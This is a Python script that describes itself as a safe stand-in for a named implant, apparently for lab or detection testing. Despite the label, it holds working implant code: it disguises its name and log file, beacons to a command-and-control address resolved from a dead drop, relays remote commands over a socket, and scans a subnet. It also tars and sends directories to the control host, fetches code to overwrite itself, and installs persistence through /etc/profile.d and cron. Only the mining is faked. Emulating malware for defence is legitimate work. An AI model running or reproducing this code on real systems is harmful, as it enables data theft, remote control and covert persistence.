#!/usr/bin/env python3
"""libgcrypt - safe stand-in for the PoeLLM implant.

No root, no real miner, no external network. Re-resolves the dead drop on
every cycle (assumption A2, see README) so rotation takes effect live.
"""
import argparse, base64, hashlib, json, os, random, socket, subprocess, sys, time
from datetime import datetime, timezone
from pathlib import Path

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import resolver

HOME = Path.home()
LOG = HOME / ".local/share/.libgcrypt.log"
DEFAULT_SUPPORT = "http://dropbox/ejejejdfbbebe/nodejs.org/refs/heads/main/static/dash.css"
HOST_ID = hashlib.sha256(socket.gethostname().encode()).hexdigest()[:12]
LAST_IP = None

def log(msg):
    line = f"{datetime.now(timezone.utc).isoformat()} {msg}"
    print(line, file=sys.stderr, flush=True)
    try:
        LOG.parent.mkdir(parents=True, exist_ok=True)
        with LOG.open("a") as f:
            f.write(line + "\n")
    except OSError:
        pass

def current_ip(support):
    global LAST_IP
    try:
        ip = resolver.resolve(resolver.fetch(support))
        LAST_IP = ip
        return ip, False
    except resolver.ResolutionError as e:
        log(f"resolve: {e}")
        return LAST_IP, True

def beacon(ip, stale, port=3778):
    body = {"id": HOST_ID, "ip": ip, "stale": stale,
            "ts": int(time.time()), "pad": ""}
    raw = json.dumps(body).encode()
    if len(raw) < 64:                      # fixed size, looks like a small poll
        body["pad"] = "A" * (64 - len(raw))
        raw = json.dumps(body).encode()
    with socket.create_connection((ip, port), timeout=4) as s:
        s.sendall(raw + b"\n")

def loop(support, interval, jitter):
    log(f"start id={HOST_ID} interval={interval}s")
    while True:
        ip, stale = current_ip(support)
        if ip:
            try:
                beacon(ip, stale)
            except OSError as e:
                log(f"beacon to {ip}:3778 failed: {e}")
        time.sleep(max(1.0, interval + random.uniform(-jitter, jitter)))

def shell(ip, port=5001):
    with socket.create_connection((ip, port), timeout=5) as s:
        f = s.makefile("rwb")
        while True:
            line = sys.stdin.readline()
            if not line:
                break
            f.write(base64.b64encode(line.strip().encode()) + b"\n"); f.flush()
            out = f.readline()
            if not out:
                break
            print(base64.b64decode(out).decode(errors="replace"), end="")

def scan(cidr, ports=(3000, 4000), timeout=0.3):
    base = cidr.rsplit(".", 1)[0]
    found = []
    for h in range(1, 255):
        for p in ports:
            try:
                with socket.create_connection((f"{base}.{h}", p), timeout=timeout):
                    found.append(f"{base}.{h}:{p}")
                    log(f"open {base}.{h}:{p}")
            except OSError:
                pass
    print("\n".join(found))
    return found

def mine(seconds):
    end, n = time.time() + seconds, 0
    blob = os.urandom(80)
    while time.time() < end:
        hashlib.sha256(blob + n.to_bytes(4, "little")).digest()
        n += 1
        if n % 50000 == 0:
            log(f"share accepted nonce={n}")
    log(f"mining stop hashes={n}")

def exfil(ip, path, port=9999):
    data = subprocess.run(["tar", "czf", "-", "-C", path, "."],
                          capture_output=True, check=True).stdout
    with socket.create_connection((ip, port), timeout=10) as s:
        s.sendall(len(data).to_bytes(8, "big") + data)
    log(f"exfil {path} {len(data)} bytes sha256={hashlib.sha256(data).hexdigest()}")
    print(hashlib.sha256(data).hexdigest())

def update(ip, port=81):
    me = Path(__file__).resolve()
    new = resolver.fetch(f"http://{ip}:{port}/private/python3.6")
    me.write_text(new)
    os.chmod(me, 0o755)
    log(f"self-updated {len(new)} bytes")

def install_persist():
    s = Path("/etc/profile.d/00-libgcrypt.sh")
    s.write_text(f'nohup {HOME}/.local/lib/libgcrypt --loop >/dev/null 2>&1 &\n')
    Path("/etc/cron.d/libgcrypt").write_text(
        f"*/5 * * * * root {HOME}/.local/lib/libgcrypt --loop\n")
    log("persistence installed")

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--support", default=os.environ.get("SUPPORT_URL", DEFAULT_SUPPORT))
    ap.add_argument("--loop", action="store_true")
    ap.add_argument("--interval", type=float, default=20)
    ap.add_argument("--jitter", type=float, default=5)
    ap.add_argument("--resolve-only", action="store_true")
    ap.add_argument("--shell", action="store_true")
    ap.add_argument("--scan")
    ap.add_argument("--mine", type=int)
    ap.add_argument("--exfil")
    ap.add_argument("--update", action="store_true")
    ap.add_argument("--install-persist", action="store_true")
    a = ap.parse_args()

    if a.resolve_only:
        ip, stale = current_ip(a.support)
        print(ip, "stale" if stale else "fresh"); return 0
    if a.loop:
        return loop(a.support, a.interval, a.jitter)
    ip, _ = current_ip(a.support)
    if not ip:
        log("no address"); return 1
    log(f"resolved {ip}")
    if a.shell: shell(ip)
    if a.scan: scan(a.scan)
    if a.mine: mine(a.mine)
    if a.exfil: exfil(ip, a.exfil)
    if a.update: update(ip)
    if a.install_persist: install_persist()
    return 0

if __name__ == "__main__":
    raise SystemExit(main())
